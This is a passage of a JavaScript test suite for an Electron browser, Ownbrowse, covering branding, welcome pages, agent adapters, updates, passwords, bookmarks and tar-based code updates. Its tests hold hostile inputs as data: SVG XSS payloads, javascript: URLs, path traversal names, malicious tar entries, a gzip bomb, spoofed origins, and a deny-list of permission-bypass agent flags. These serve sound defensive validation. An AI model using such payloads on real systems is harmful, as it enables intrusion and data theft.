  const cat = I18N.catalogOf("pt-BR"); assert.ok(Object.keys(cat).length > 500);
  for (const [k, v] of Object.entries(cat)) { assert.ok(typeof v === "string" && v.trim(), k); const ph = s => (s.match(/\{\d+\}/g) || []).sort().join(); assert.equal(ph(v), ph(k), `${k} -> ${v}`); }
});

const BRAND = require("../src/main/branding.js");
test("branding: a logo/icon is accepted only when it is a real, small PNG or a plain SVG", () => {
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(40, 1)]);
  assert.ok(BRAND.logoDataUrl("logo.png", png).startsWith("data:image/png;base64,")); assert.equal(BRAND.logoDataUrl("logo.png", Buffer.from("not a png at all, just text of some length")), "");
  assert.equal(BRAND.logoDataUrl("logo.png", Buffer.concat([png, Buffer.alloc(BRAND.MAX_LOGO)])), "");                                  // too big
  const svg = s => BRAND.logoDataUrl("logo.svg", Buffer.from(s));
  assert.ok(svg('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"/></svg>').startsWith("data:image/svg+xml;base64,"));
  assert.ok(svg('<?xml version="1.0"?>\n<!-- c -->\n<svg viewBox="0 0 1 1"><use href="#a"/></svg>'));
  for (const bad of ['<svg><script>alert(1)</script></svg>', '<svg onload="alert(1)"></svg>', '<svg><image href="https://evil.example/x.png"/></svg>', '<!DOCTYPE svg [<!ENTITY a "b">]><svg></svg>', '<svg><foreignObject>x</foreignObject></svg>', "<html><body>no</body></html>", "", "<svg"]) assert.equal(svg(bad), "", bad);
  assert.equal(BRAND.logoDataUrl("logo.gif", png), ""); assert.equal(BRAND.logoDataUrl("../etc/passwd", png), "");
  assert.ok(BRAND.isPng(png, BRAND.MAX_ICON) && !BRAND.isPng(png.subarray(0, 12), BRAND.MAX_ICON) && !BRAND.isPng("x", 10));
});

const WEL = require("../src/main/welcome.js");
test("welcome: shortcuts are shown for the system, paths are escaped, nothing loads from outside, buttons ask only for fixed actions", () => {
  const html = (over = {}) => WEL.welcomeHtml({ tr: s => s, keys: { "CommandOrControl+T": "palette-new-tab", "CommandOrControl+Shift+D": "split-screen" }, mac: true, version: "1.2.3", configDir: "/home/<b>x</b>/.config/ownbrowse", dataDir: "/d?a=1&b=2", logo: "data:image/svg+xml;base64,AAAA", ...over });
  const mac = html(), win = html({ mac: false });
  assert.ok(mac.includes("<kbd>⌘T</kbd>") && mac.includes("<kbd>⌘⇧D</kbd>") && win.includes("<kbd>Ctrl+T</kbd>") && win.includes("<kbd>Ctrl+Shift+D</kbd>"));
  assert.ok(!mac.includes("<b>x</b>") && mac.includes("&lt;b&gt;x&lt;/b&gt;") && mac.includes("a=1&amp;b=2"));                                     // paths are data
  assert.ok(!/(src|href)=["']https?:/i.test(mac) && /default-src 'none'/.test(mac) && !/connect-src|frame-src/.test(mac));                                // no network, no frames
  const actions = [...mac.matchAll(/data-action="([^"]+)"/g)].map(m => m[1]); assert.ok(actions.length >= 8 && actions.every(a => WEL.ACTIONS.includes(a)), actions.join());
  assert.equal(WEL.showKey("Control+Alt+Shift+Escape", false), "Ctrl+Alt+Shift+Escape"); assert.equal(WEL.keyOf({ "X": "a", "Y": "b" }, "b"), "Y"); assert.equal(WEL.keyOf(null, "b"), "");
  assert.equal(WEL.esc(`<&>"'`), "&lt;&amp;&gt;&quot;&#39;");
  assert.ok(html({ tr: s => "T:" + s }).includes("T:Welcome to Ownbrowse"));                                                                                 // every text goes through tr()
});

test("interface: every id referenced by aria-*/for exists, and every CSS class the JS puts on an element has a rule (guards the renames)", () => {
  const read = f => fs.readFileSync(path.join(__dirname, "..", f), "utf8"), html = read("src/shell/index.html"), js = read("src/shell/shell.js"), css = read("src/shell/base.css");
  const ids = new Set([...[...html.matchAll(/\bid="([^"]+)"/g)].map(m => m[1]), ...[...js.matchAll(/\bid:\s*"([^"$]+)"/g)].map(m => m[1])]);   // (ids made by the JS count too)
  for (const m of html.matchAll(/(?:aria-labelledby|aria-describedby|aria-controls| for)="([^"]+)"/g)) assert.ok(ids.has(m[1]), `id "${m[1]}" does not exist`);
  for (const m of js.matchAll(/\$\("#([a-z0-9-]+)"\)/g)) assert.ok(ids.has(m[1]) || /^(downloads-panel|imp-[a-z]+|cfg-[a-z]+)$/.test(m[1]), `$("#${m[1]}") does not exist in index.html`);
  const rules = new Set([...css.matchAll(/\.([a-z][a-z0-9-]+)/g)].map(m => m[1])), used = new Set();
  for (const m of js.matchAll(/className:\s*"([^"$]*)"/g)) m[1].trim().split(/\s+/).filter(Boolean).forEach(c => used.add(c));
  for (const m of js.matchAll(/classList\.(?:add|remove|toggle|contains)\("([^"]+)"/g)) used.add(m[1]);
  for (const m of js.matchAll(/"(rev-[a-z-]+)"/g)) used.add(m[1]);
  for (const c of ["tab", "fav", "bar", "hint", "icon"]) used.delete(c) || 0;
  const unknown = [...used].filter(c => !rules.has(c) && !["favicon", "title", "pill-text", "app-logo", "download", "download-info", "download-name", "rev-pre", "rev-mono", "empty", "mac", "download-info", "level-"].includes(c));
  assert.deepEqual(unknown, [], "classes without a CSS rule: " + unknown.join());
});

test("terminals: the built-in profile name and every key are language-independent (approvals must survive a language change)", () => {
  const I = require("../src/main/i18n.js"), TM2 = require("../src/main/terminals.js"), names = lang => I.withLanguage(lang, () => TM2.builtins({ shell: "/bin/sh", hasClaude: true }).map(p => p.name).join());
  assert.equal(names("en"), "System shell,Claude Code"); assert.equal(names("pt-BR"), names("en"));
});

test("state: the welcome page can be a favorite (the only internal address allowed in pinnedTabs); other made-up addresses are still dropped", () => {
  const st = cleanState({ spaces: [{ id: 1, name: "Main", color: "#7c7cf5", pinnedTabs: [{ url: "ownbrowse:welcome", title: "Welcome" }, { url: "ownbrowse:other" }, { url: "javascript:alert(1)" }, { url: "https://example.com/" }] }], activeSpace: 1 });
  assert.deepEqual(st.spaces[0].pinnedTabs.map(f => f.url), ["ownbrowse:welcome", "https://example.com/"]);
});

test("settings: favorites_view accepts icons and list, refuses anything else", () => {
  const base = { tab_layout: "arc", search: "https://www.google.com/search?q=%s", home: "https://www.google.com" };
  assert.equal(validateSettings({ ...base, favorites_view: "list" }), null); assert.equal(validateSettings({ ...base, favorites_view: "icons" }), null);
  assert.match(validateSettings({ ...base, favorites_view: "grid" }), /favorites_view/);
});

test("welcome: the settings it offers are exactly the values the validator accepts, the current one is pressed, and only whitelisted keys are in the page", () => {
  const U = require("../src/main/url.js"), W = require("../src/main/welcome.js");
  for (const [key, values] of Object.entries(W.SETTINGS)) assert.deepEqual(values, U.SETTINGS_FIELDS[key].values, key);
  const html = W.welcomeHtml({ tr: s => s, keys: {}, mac: true, version: "1", configDir: "/c", dataDir: "/d", settings: { theme: "light", favorites_view: "list" } });
  assert.ok(/data-setting="theme" data-value="light" aria-pressed="true"/.test(html) && /data-setting="theme" data-value="dark" aria-pressed="false"/.test(html) && /data-setting="favorites_view" data-value="list" aria-pressed="true"/.test(html));
  const keys = [...html.matchAll(/data-setting="([^"]+)"/g)].map(m => m[1]); assert.ok(keys.length && keys.every(k => Object.hasOwn(W.SETTINGS, k)));
});

test("agent: QUESTION / NEEDS_CLONE on the last line become boxes; follow-ups are cleaned and reach the prompt as data", () => {
  const A2 = require("../src/main/agent.js");
  assert.deepEqual(A2.parseSignal("thinking\nQUESTION: red or blue?"), { text: "thinking", question: "red or blue?" });
  assert.deepEqual(A2.parseSignal("x\nNEEDS_CLONE: move the sidebar\n"), { text: "x", needsClone: "move the sidebar" });
  assert.deepEqual(A2.parseSignal("QUESTION: in the middle\nand then more text"), { text: "QUESTION: in the middle\nand then more text" });   // only the LAST line counts
  assert.deepEqual(A2.parseSignal("all done"), { text: "all done" });
  const f = A2.cleanFollowUps([{ question: "q\u0007", answer: "a" }, { question: 1, answer: "x" }, null]); assert.deepEqual(f, [{ question: "q ", answer: "a" }]);
  assert.equal(A2.cleanFollowUps("nope").length, 0); assert.equal(A2.cleanFollowUps(Array(9).fill({ question: "q", answer: "a" })).length, 5);
  const p = A2.buildPrompt("make it nicer", [{ question: "Which color?", answer: "red" }]);
  assert.ok(p.includes("Q: Which color?\nA: red") && p.includes("QUESTION:") && p.includes("NEEDS_CLONE:") && !A2.buildPrompt("x").includes("The conversation so far"));
});

test("agent adapters: every supported program uses headless arguments without blanket permissions", () => {
  const A3 = require("../src/main/agent.js"), U = require("../src/main/url.js");
  assert.deepEqual(A3.AUTO_AGENT_IDS, ["claude", "codex", "gemini"]); assert.deepEqual(U.SETTINGS_FIELDS.agent.values, ["auto", ...A3.AGENT_IDS]);
  for (const id of A3.AGENT_IDS) {
    const argv = A3.argvFor(id, "/cfg"); assert.ok(argv.length > 0, id);
    assert.ok(!argv.some(a => /yolo|dangerously|bypass|danger-full-access|allow-all|--yes|^-y$/i.test(a)), `${id} argv must not widen permissions: ${argv.join(" ")}`);
    assert.ok(A3.visibleCommand("/bin/x", id, "/cfg").startsWith("/bin/x "));
  }
  assert.ok(A3.argvFor("codex", "/cfg").join(" ").includes("-C /cfg -s workspace-write") && A3.argvFor("codex", "/cfg").at(-1) === "-");   // sandbox on, prompt from stdin
  assert.ok(A3.AGENTS.codex.experimental && A3.AGENTS.gemini.experimental && !A3.AGENTS.claude.experimental);
  assert.deepEqual(A3.argvFor("nope", "/cfg"), []);
  const base = { tab_layout: "arc", search: "https://www.google.com/search?q=%s", home: "https://www.google.com" };
  assert.equal(U.validateSettings({ ...base, agent: "codex" }), null); assert.equal(U.validateSettings({ ...base, agent: "copilot" }), null);
});

test("updates: versions compare right, only a safe release page is accepted, and a failure never throws", async () => {
  const UP = require("../src/main/updates.js");
  assert.ok(UP.isNewer("0.2.0", "0.1.9") && UP.isNewer("v1.0.0", "0.99.99") && UP.isNewer("0.2.0", "0.2.0-beta") && !UP.isNewer("0.2.0-beta", "0.2.0") && !UP.isNewer("0.1.0", "0.1.0") && !UP.isNewer("junk", "0.1.0") && !UP.isNewer("0.2.0", "junk"));
  assert.equal(UP.apiUrl("me/ownbrowse"), "https://api.github.com/repos/me/ownbrowse/releases/latest"); assert.equal(UP.apiUrl(""), null); assert.equal(UP.apiUrl("a/b/c"), null); assert.equal(UP.apiUrl("../x"), null);
  const good = { tag_name: "v0.2.0", html_url: "https://github.com/me/ownbrowse/releases/tag/v0.2.0", name: "Second" };
  assert.deepEqual(UP.readRelease(good, "me/ownbrowse"), { version: "0.2.0", url: good.html_url, name: "Second", assets: {} });
  const releasePath = "https://github.com/me/ownbrowse/releases";
  for (const tag of ["0.2.0", "V0.2.0", "v0.2.0-rc.1"]) {
    const html_url = `${releasePath}/tag/${tag}`;
    assert.equal(UP.readRelease({ ...good, tag_name: tag, html_url }, "me/ownbrowse")?.url, html_url);
  }
  for (const html_url of [
    `${releasePath}/tag/../../issues`,
    `${releasePath}/tag/./v0.2.0`,
    `${releasePath}/tag/v0.2.1`,
    `${good.html_url}/extra`, `${good.html_url}?tab=readme`, `${good.html_url}#notes`, `${good.html_url}?`, `${good.html_url}#`,
    good.html_url.replace("https:", "http:"),
    good.html_url.replace("github.com", "github.com.example"),
    good.html_url.replace("github.com", "user:pass@github.com"),
    good.html_url.replace("github.com", "github.com:444"),
  ]) assert.equal(UP.readRelease({ ...good, html_url }, "me/ownbrowse"), null, html_url);
  for (const bad of [{ ...good, html_url: "https://evil.example/releases/" }, { ...good, html_url: "https://github.com/other/repo/releases/tag/v1" }, { ...good, html_url: "javascript:alert(1)" }, { ...good, draft: true }, { ...good, prerelease: true }, { ...good, tag_name: "banana" }, null, "x"])
    assert.equal(UP.readRelease(bad, "me/ownbrowse"), null, JSON.stringify(bad));
  const ok = body => UP.check({ repo: "me/ownbrowse", current: "0.1.0", fetchText: async () => body });
  assert.equal((await ok(JSON.stringify(good))).state, "newer"); assert.equal((await UP.check({ repo: "me/ownbrowse", current: "0.2.0", fetchText: async () => JSON.stringify(good) })).state, "current");
  assert.equal((await ok("not json")).state, "unavailable"); assert.equal((await ok("x".repeat(300000))).state, "unavailable");
  assert.equal((await UP.check({ repo: "me/ownbrowse", current: "0.1.0", fetchText: async () => { throw new Error("offline"); } })).state, "unavailable");
  assert.equal((await UP.check({ repo: "", current: "0.1.0", fetchText: async () => { throw new Error("must not be called"); } })).reason, "no update source");
});

test("private space: partition is non-persistent and the space never reaches state.json", () => {
  const P = require("../src/main/private.js"), S = require("../src/main/spellcheck.js");
  assert.equal(P.privatePartition(7), "private-7");
  assert.ok(!P.privatePartition(7).startsWith("persist:"));
  P.markPrivate(7); assert.ok(P.isPrivateSpace(7) && !P.isPrivateSpace(8)); P.unmarkPrivate(7); assert.ok(!P.isPrivateSpace(7));
  const list = [{ id: 1 }, { id: 2, private: true }];
  assert.deepEqual(P.persistable(list), [{ id: 1 }]);
  const saved = cleanState({ version: 1, activeSpace: 2, spaces: [{ id: 1, name: "a", color: "#112233", pinnedTabs: [] }, { id: 2, name: "p", color: "#4c1d95", private: true, pinnedTabs: [] }] });
  assert.deepEqual(saved.spaces.map(e => e.id), [1]);
  assert.equal(saved.activeSpace, 1);
  assert.equal(validateSettings({ tab_layout: "arc", spellcheck: "yes" }) !== undefined, true);
  assert.deepEqual(S.languages("pt-BR", ["en-US", "pt-BR", "fr"]), ["pt-BR", "en-US"]);
  assert.deepEqual(S.languages("de", ["en-US"]), ["en-US"]);
});

const { buildUserAgent, clientHints, validUserAgent } = require("../src/main/compat.js");
test("compat: Chrome-shaped user agent and hints, no Electron, same major", () => {
  for (const platform of ["darwin", "win32", "linux"]) {
    const ua = buildUserAgent({ chrome: "134.0.6998.88", platform, arch: "x64" }), h = clientHints({ chrome: "134.0.6998.88", platform });
    assert.match(ua, /^Mozilla\/5\.0 \(.+\) AppleWebKit\/537\.36 \(KHTML, like Gecko\) Chrome\/134\.0\.0\.0 Safari\/537\.36$/);
    assert.ok(!/Electron|Ownbrowse/i.test(ua + JSON.stringify(h)));
    assert.match(h["Sec-CH-UA"], /"Chromium";v="134", "Google Chrome";v="134"/); assert.equal(h["Sec-CH-UA-Mobile"], "?0");
  }
  assert.match(buildUserAgent({ chrome: "134.0.0.0", platform: "darwin" }), /Macintosh; Intel Mac OS X/);
  assert.match(buildUserAgent({ chrome: "134.0.0.0", platform: "win32" }), /Windows NT 10\.0; Win64; x64/);
  assert.match(buildUserAgent({ chrome: "134.0.0.0", platform: "linux", arch: "arm64" }), /Linux aarch64/);
  assert.deepEqual(["darwin", "win32", "linux"].map(p => clientHints({ chrome: "1", platform: p })["Sec-CH-UA-Platform"]), ['"macOS"', '"Windows"', '"Linux"']);
});
test("compat: user_agent setting is empty or 20..300 printable ASCII", () => {
  const base = { tab_layout: "top", search: "https://d.com/?q=%s", home: "https://d.com" };
  assert.equal(validateSettings({ ...base, user_agent: "" }), null);
  assert.equal(validateSettings({ ...base, user_agent: "Mozilla/5.0 (X11; Linux) Test/1" }), null);
  for (const bad of ["short", "x".repeat(301), "Mozilla/5.0 é accent long enough", "Mozilla/5.0 line\nbreak enough", 5]) assert.ok(validateSettings({ ...base, user_agent: bad }), String(bad));
  assert.ok(validUserAgent("") && !validUserAgent(null));
});

const BM = require("../src/main/bookmarks.js");
test("bookmark paths are reused until the folder list is replaced", () => {
  let reads = 0;
  const initial = [{ id: "f1", get name() { reads++; return "Work"; }, parent: "" }, { id: "f2", name: "Deep", parent: "f1" }, { id: "f3", name: "Other", parent: "" }];
  assert.equal(BM.pathOf(initial, "f2"), "Work / Deep");
  const warmReads = reads;
  assert.equal(BM.pathOf(initial, "f2"), "Work / Deep");
  assert.equal(reads, warmReads);
  const renamed = BM.renameFolder(initial, "f1", "Renamed");
  assert.equal(BM.pathOf(renamed, "f2"), "Renamed / Deep");
  const moved = BM.moveFolder(renamed, "f1", "f3");
  assert.equal(BM.pathOf(moved, "f2"), "Other / Renamed / Deep");
  const deleted = BM.deleteFolder(moved, [], "f1").folders;
  assert.deepEqual(deleted.map(folder => folder.id), ["f3"]);
  for (const id of ["f1", "", undefined]) assert.equal(BM.pathOf(deleted, id), "");
  const imported = BM.fromPaths(deleted, [{ folder: "Other / New" }]);
  assert.equal(imported.items[0].folder, "f4");
  assert.equal(BM.pathOf(imported.folders, "f4"), "Other / New");
  const loaded = BM.cleanBookmarks({ version: 2, folders: [{ id: "f2", name: "Loaded", parent: "" }], items: [] });
  assert.equal(BM.pathOf(loaded.folders, "f2"), "Loaded");
});
test("bookmark paths keep the first folder when import produces a duplicate ID", () => {
  const id = "f9007199254740992";
  const { folders } = BM.cleanBookmarks({ version: 2, folders: [
    { id, name: "Original", parent: "" },
    { id: "f1", name: "Child", parent: id },
  ], items: [] });
  const imported = BM.fromPaths(folders, [{ folder: "Imported" }]);
  assert.equal(imported.items[0].folder, id);
  assert.equal(BM.pathOf(imported.folders, id), "Original");
  assert.equal(BM.pathOf(imported.folders, "f1"), "Original / Child");
});
test("bookmark folders: a v1 file (folder as a path text) migrates to folder ids", () => {
  const r = BM.cleanBookmarks({ version: 1, items: [{ url: "https://a.com", t: 1, folder: "Bar / Work" }, { url: "https://b.com", t: 2, folder: "Bar" }, { url: "https://c.com", t: 3 }] });
  assert.deepEqual(r.folders, [{ id: "f1", name: "Bar", parent: "" }, { id: "f2", name: "Work", parent: "f1" }]);
  assert.deepEqual(r.items.map(m => m.folder), ["f2", "f1", undefined]);
  assert.equal(BM.pathOf(r.folders, "f2"), "Bar / Work");
});
test("bookmark folders: create, rename, move, delete; a cycle and junk are refused", () => {
  let f = BM.createFolder([], " Work ").folders; assert.deepEqual(f, [{ id: "f1", name: "Work", parent: "" }]);
  f = BM.createFolder(f, "Deep", "f1").folders;
  for (const bad of [["", ""], ["x", "f9"], [{}, ""], ["a".repeat(5), 5]]) assert.equal(BM.createFolder(f, bad[0], bad[1]), null, JSON.stringify(bad));
  assert.equal(BM.renameFolder(f, "f2", "\u0000 "), null); assert.equal(BM.renameFolder(f, "f9", "x"), null); assert.equal(BM.renameFolder(f, "f2", "Renamed")[1].name, "Renamed");
  assert.equal(BM.moveFolder(f, "f1", "f1"), null); assert.equal(BM.moveFolder(f, "f1", "f2"), null);   // into itself, into its own child
  assert.equal(BM.moveFolder(f, "f2", "")[1].parent, "");
  let deep = []; for (let i = 0; i < 8; i++) deep = BM.createFolder(deep, "n", deep.at(-1)?.id ?? "").folders;
  assert.equal(BM.createFolder(deep, "too deep", deep.at(-1).id), null);
  const items = [{ url: "https://a.com", title: "", t: 1, folder: "f2" }, { url: "https://b.com", title: "", t: 2 }];
  assert.equal(BM.moveBookmark(f, items, "https://b.com", "f9"), null); assert.equal(BM.moveBookmark(f, items, "https://zzz.com", "f1"), null);
  assert.equal(BM.moveBookmark(f, items, "https://b.com", "f1")[1].folder, "f1"); assert.equal("folder" in BM.moveBookmark(f, items, "https://a.com", "")[0], false);
  const outside = { id: "f4", name: "Keep", parent: "", order: 3 };
  const tree = [{ id: "f3", name: "Deeper", parent: "f2" }, ...f, outside];
  const links = [...items, { url: "https://deep.example/", folder: "f3" }, { url: "https://keep.example/", folder: "f4", order: 2 }];
  const d = BM.deleteFolder(tree, links, "f1");
  assert.deepEqual(d.folders, [outside]); assert.deepEqual(d.items, [links[1], links[3]]);
  assert.equal(BM.deleteFolder(tree, links, "f9"), null);
  assert.deepEqual(BM.deleteFolder(tree, links, "f2").folders, [f[0], outside]);
});
test("bookmark folders: the v2 file drops cycles, orphans and bookmarks in unknown folders; the star files into Unsorted", () => {
  const r = BM.cleanBookmarks({ version: 2, folders: [{ id: "f1", name: "A", parent: "f2" }, { id: "f2", name: "B", parent: "f1" }, { id: "f3", name: "C", parent: "f9" }, { id: "f4", name: "ok", parent: "" }, { id: "f4", name: "dup", parent: "" }, { id: "x", name: "bad id", parent: "" }],
    items: [{ url: "https://a.com", t: 1, folder: "f4" }, { url: "https://b.com", t: 1, folder: "f1" }] });
  assert.deepEqual(r.folders, [{ id: "f4", name: "ok", parent: "" }]); assert.deepEqual(r.items.map(m => m.folder), ["f4", undefined]);
  const u = BM.ensurePath([], BM.UNSORTED); assert.equal(BM.ensurePath(u.folders, BM.UNSORTED).folders.length, 1);   // it is created once
});
const H = require("../src/main/history.js");
test("history: delete one entry and a whole day (local days); a bad day removes nothing", () => {
  const at = (d, h) => new Date(2024, 4, d, h).getTime(), m = new Map([["https://a.com", { url: "https://a.com", title: "", t: at(1, 9) }], ["https://b.com", { url: "https://b.com", title: "", t: at(1, 23) }], ["https://c.com", { url: "https://c.com", title: "", t: at(2, 0) }]]);
  assert.equal(H.dayKey(at(1, 23)), "2024-05-01");
  for (const bad of ["", "2024-5-1", "x", undefined, null, { a: 1 }]) assert.equal(H.deleteDay(m, bad), 0);
  assert.equal(H.deleteEntry(m, "https://zzz.com"), 0); assert.equal(H.deleteDay(m, "2024-05-01"), 2); assert.deepEqual([...m.keys()], ["https://c.com"]);
  assert.equal(H.deleteEntry(m, "https://c.com"), 1); assert.equal(m.size, 0);
});
test("downloads: programs and scripts are never opened from the page", () => {
  const { runnable } = require("../src/main/downloads.js");
  for (const n of ["a.exe", "b.APP", "c.sh", "d.command", "e.bat", "f.jar"]) assert.ok(runnable(n), n);
  for (const n of ["a.pdf", "b.png", "exe", "c.txt"]) assert.ok(!runnable(n), n);
});
test("library pages: the verbs the page script uses are all on the whitelist, translations cannot close the script, no innerHTML", () => {
  const L = require("../src/main/librarypages.js"), all = new Set(Object.values(L.VERBS).flat());
  assert.deepEqual(L.PAGES, ["bookmarks", "history", "downloads"]);
  for (const p of L.PAGES) {
    const html = L.libraryHtml({ tr: s => s + "</script><b>", page: p, language: "en" });
    for (const v of new Set([...html.matchAll(/\b(?:call|act)\("([a-z-]+)"/g)].map(x => x[1]))) assert.ok(all.has(v), v);
    assert.ok(!html.includes("</script><b>") && !html.includes("innerHTML"));
  }
});

const PW = require("../src/main/passwords.js");
test("passwords: origin rules (exact match, https or localhost only)", () => {
  assert.equal(PW.originOf("https://a.com/login?x=1"), "https://a.com");
  assert.equal(PW.originOf("http://localhost:3000/x"), "http://localhost:3000");
  assert.equal(PW.originOf("http://127.0.0.1:8080"), "http://127.0.0.1:8080");
  for (const bad of ["http://a.com", "ftp://a.com", "javascript:1", "file:///x", "about:blank", "https://u:p@a.com", "http://localhost.evil.test", "junk", ""]) assert.equal(PW.originOf(bad), "", bad);
  assert.ok(PW.sameOrigin("https://a.com/x", "https://a.com/y#z"));
  for (const other of ["https://www.a.com", "https://a.com.evil.test", "http://a.com", "https://a.com:8443", "https://evil-a.com"]) assert.ok(!PW.sameOrigin("https://a.com", other), other);
  const list = [{ origin: "https://a.com", username: "u" }, { origin: "https://b.a.com", username: "v" }];
  assert.deepEqual(PW.forOrigin(list, "https://a.com").map(e => e.username), ["u"]);   // no subdomain matching
  assert.deepEqual(PW.forOrigin(list, ""), []);
});
test("passwords: validation of what comes from a page", () => {
  assert.deepEqual(PW.cleanCapture({ username: "me", password: "p" }), { username: "me", password: "p", note: "" });
  assert.deepEqual(PW.cleanCapture({ password: "p" }), { username: "", password: "p", note: "" });
  for (const bad of [null, "x", {}, { password: "" }, { password: 5 }, { username: 5, password: "p" }, { password: "x".repeat(1025) }, { username: "x".repeat(1025), password: "p" }, { password: "a\nb" }]) assert.equal(PW.cleanCapture(bad), null, JSON.stringify(bad));
  assert.ok(PW.cleanCapture({ password: "x".repeat(1024) }));
});
test("passwords: never-list", () => {
  assert.deepEqual(PW.addNever([], "https://a.com"), ["https://a.com"]);
  assert.deepEqual(PW.addNever(["https://a.com"], "https://a.com"), ["https://a.com"]);
  assert.deepEqual(PW.addNever(["x"], ""), ["x"]);
});
test("passwords: CSV round trip, columns of Chrome and Firefox, hostile rows", () => {
  const list = [{ origin: "https://a.com", username: 'u,"1"', password: "p\"w,\n".replace("\n", ""), note: "n" }, { origin: "http://localhost:3000", username: "", password: "x", note: "" }];
  const out = PW.parseLogins(PW.formatCsv(list));
  assert.deepEqual(out.rows, list); assert.equal(out.invalid, 0);
  const chrome = "name,url,username,password,note\r\nA,https://a.com,me,pw,\r\n";
  assert.equal(PW.parseLogins(chrome).rows[0].password, "pw");
  const firefox = '"url","username","password","httpRealm","guid"\n"https://f.com","me","pw",,"{1}"\n';
  assert.deepEqual(PW.parseLogins(firefox).rows, [{ origin: "https://f.com", username: "me", password: "pw", note: "" }]);
  const hostile = "url,username,password\nhttp://a.com,u,p\njavascript:1,u,p\nhttps://ok.com,u,\nhttps://ok.com,u," + "x".repeat(2000) + "\nhttps://ok.com,u,good\n";
  const h = PW.parseLogins("﻿" + hostile);
  assert.equal(h.rows.length, 1); assert.equal(h.invalid, 4);
  assert.throws(() => PW.parseLogins("a,b\n1,2"));
  assert.deepEqual(PW.parseLogins("").rows, []);
  assert.ok(PW.isDuplicate([{ origin: "https://a.com", username: "u" }], { origin: "https://a.com", username: "u" }) && !PW.isDuplicate([{ origin: "https://a.com", username: "u" }], { origin: "https://a.com", username: "v" }));
});

// ---------------------------------------------------------------- code-only update (006): manifest, hostile tar, which code boots
const CUP = require("../src/main/codeupdate.js"), PACK = require("../scripts/pack-code.js");
const PROTOCOL = require("../src/main/codeprotocol.js");
const runtime = { electron: "45.5.0", abi: "143", target: PROTOCOL.target, identity: "a".repeat(64) };
const tarOf = (entries, { raw } = {}) => {   // entries: { name, data?, type? }; `raw` lets a test corrupt a header before the checksum is computed
  const parts = entries.map(e => { const d = Buffer.from(e.data ?? ""), h = PACK.header(e.name, d.length); if (e.type) { h.write(e.type, 156); h.write("        ", 148); let s = 0; for (const b of h) s += b; h.write(s.toString(8).padStart(6, "0") + "\0 ", 148); } return Buffer.concat([h, d, Buffer.alloc((512 - (d.length % 512)) % 512)]); });
  return Buffer.concat([...parts, Buffer.alloc(1024)]);
};
test("code update: the tar reader reads a good pack and refuses every hostile entry", () => {
  const good = CUP.readTar(tarOf([{ name: "package.json", data: "{}" }, { name: "src/main/main.js", data: "x" }, { name: "src", type: "5" }, { name: "node_modules/@xterm/xterm/lib/xterm.js", data: "y" }]));
  assert.deepEqual(good.map(f => f.name), ["package.json", "src/main/main.js", "node_modules/@xterm/xterm/lib/xterm.js"]);
  for (const name of ["/etc/passwd", "../x", "src/../../x", "src/./a", "src//a", "src\\a", "C:/x", "evil/a.js", "node_modules/left-pad/i.js", "node_modules/@xterm/xterm/prebuilds/native.node", "src/boot.js", "src/file:stream", "package.json/x", "SRC/a"]) assert.throws(() => CUP.readTar(tarOf([{ name, data: "x" }])), /./, name);
  for (const type of ["2", "1", "3", "4", "6", "x", "g", "L"]) assert.throws(() => CUP.readTar(tarOf([{ name: "src/a", type, data: "" }])), /type not allowed/, type);   // symlink, hardlink, devices, fifo, pax, GNU
  const cut = tarOf([{ name: "src/a", data: "x".repeat(2000) }]).subarray(0, 700); assert.throws(() => CUP.readTar(cut), /cut short/);
  const bad = tarOf([{ name: "src/a", data: "x" }]); bad[0] ^= 1; assert.throws(() => CUP.readTar(bad), /checksum/);
  assert.throws(() => CUP.readTar(tarOf(Array.from({ length: CUP.MAX_FILES + 1 }, (_, i) => ({ name: `src/${i}` })))), /too many files/);
  assert.throws(() => CUP.readTar(tarOf([{ name: "src/a", data: Buffer.alloc(CUP.MAX_TOTAL / 2 + 1) }, { name: "src/b", data: Buffer.alloc(CUP.MAX_TOTAL / 2 + 1) }])), /too big/);
  assert.throws(() => CUP.gunzip(require("node:zlib").gzipSync(Buffer.alloc(CUP.MAX_TOTAL + 5 * 1024 * 1024))), /./);   // a gzip bomb stops at the cap
});
test("code update: the manifest and the checksum list are validated", () => {
  const m = { protocol: 2, version: "0.3.0", runtime, file: PROTOCOL.packName("0.3.0", runtime.target), sha256: "a".repeat(64), size: 1000 };
  assert.deepEqual(CUP.readManifest(m), m);
  for (const bad of [null, [], { ...m, version: "0.3" }, { ...m, version: "0.3.0-beta" }, { ...m, file: "../x.tar.gz" }, { ...m, file: "ownbrowse-code-0.4.0.tar.gz" }, { ...m, sha256: "A".repeat(64) }, { ...m, size: 0 }, { ...m, size: CUP.MAX_PACK + 1 }, { ...m, protocol: 1 }, { ...m, runtime: null }, { ...m, runtime: { ...runtime, electron: "latest" } }]) assert.equal(CUP.readManifest(bad), null, JSON.stringify(bad));
  assert.deepEqual({ ...CUP.parseSums(`${"b".repeat(64)}  one.tar.gz\n${"C".repeat(64)} *two\nnonsense\n${"d".repeat(64)}  ../evil`) }, { "one.tar.gz": "b".repeat(64), two: "c".repeat(64) });
});
test("code update: chooseCode picks an update only when everything agrees, and rolls back otherwise", () => {
  const ok = { ok: true, runtime }, base = { bundledVersion: "0.2.0", runtime, bootState: null, inspect: () => ok };
  const cur = (version, previous = null, badVersions = []) => ({ version, previous, badVersions });
  assert.equal(CUP.chooseCode({ ...base, current: null }).version, null);
  const run = CUP.chooseCode({ ...base, current: cur("0.3.0") });
  assert.deepEqual([run.version, run.bootState, run.keep], ["0.3.0", { version: "0.3.0", attempts: 1 }, ["0.3.0"]]);
  assert.equal(CUP.chooseCode({ ...base, current: cur("0.2.0") }).version, null, "not newer than the bundled");
  assert.equal(CUP.chooseCode({ ...base, bundledVersion: "0.4.0", current: cur("0.3.0") }).current.version, null, "a full installer caught up: the update is dropped");
  for (const diff of [{ electron: "44.0.0" }, { identity: "b".repeat(64) }, { abi: "999" }, { target: runtime.target === "win32-arm64" ? "darwin-x64" : "win32-arm64" }]) {
    assert.equal(CUP.chooseCode({ ...base, current: cur("0.3.0"), inspect: () => ({ ok: true, runtime: { ...runtime, ...diff } }) }).version, null);
  }
  assert.equal(CUP.chooseCode({ ...base, runtime: null, current: cur("0.3.0") }).version, null);
  assert.equal(CUP.chooseCode({ ...base, current: cur("0.3.0"), inspect: () => ({ ok: false }) }).version, null, "broken folder");
